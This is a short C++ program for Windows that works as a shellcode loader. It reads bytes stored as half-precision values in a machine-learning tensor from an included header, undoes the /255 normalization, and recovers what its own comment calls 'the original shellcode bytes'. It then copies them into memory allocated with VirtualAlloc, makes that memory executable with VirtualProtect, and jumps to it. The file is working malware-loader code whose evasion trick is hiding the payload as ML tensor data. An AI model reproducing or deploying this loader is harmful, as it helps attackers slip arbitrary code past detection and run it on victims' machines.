#include <windows.h> 
#include <winrt/Windows.Foundation.Collections.h>
#include <winrt/Windows.AI.MachineLearning.h>
#include <vector>
#include <string.h>
#include <cmath>

using namespace winrt;
using namespace winrt::Windows::AI::MachineLearning;

#include <DirectXPackedVector.h>
#include "tensor.h" //The const unsigned char tensor_data[] and tensor_data_len


int main(){
    // Recreat the Tensor 

    const uint16_t* halfs = reinterpret_cast<const uint16_t*>(tensor_data);
size_t n = tensor_data_len / 2;

std::vector<float> floats(n);
for (size_t i = 0; i < n; ++i)
    floats[i] = DirectX::PackedVector::XMConvertHalfToFloat(halfs[i]);

std::vector<int64_t> shape{ 1, static_cast<int64_t>(n) };
TensorFloat16Bit tensor = TensorFloat16Bit::CreateFromArray(
    shape, array_view<float const>(floats.data(), floats.data() + n));


    //revert the normalization

    auto view = tensor.GetAsVectorView();
    std::vector<unsigned char> restored(view.Size());
for (uint32_t i = 0; i < view.Size(); ++i) {
    float v = view.GetAt(i) * 255.0f;          // undo the /255
    long  b = lround(v);                        // round to nearest, not floor
    if (b < 0)   b = 0;                          // clamp just in case
    if (b > 255) b = 255;
    restored[i] = (unsigned char)b;     //restored is now the original shellcode bytes. 
}

unsigned char* bytes = restored.data();
size_t bytes_len = restored.size();

LPVOID allocBuf = VirtualAlloc(NULL, bytes_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

memcpy(allocBuf, bytes, bytes_len);

DWORD oldProtect;
VirtualProtect(allocBuf, bytes_len, PAGE_EXECUTE_READ, &oldProtect);

((void(*)())allocBuf)();
}
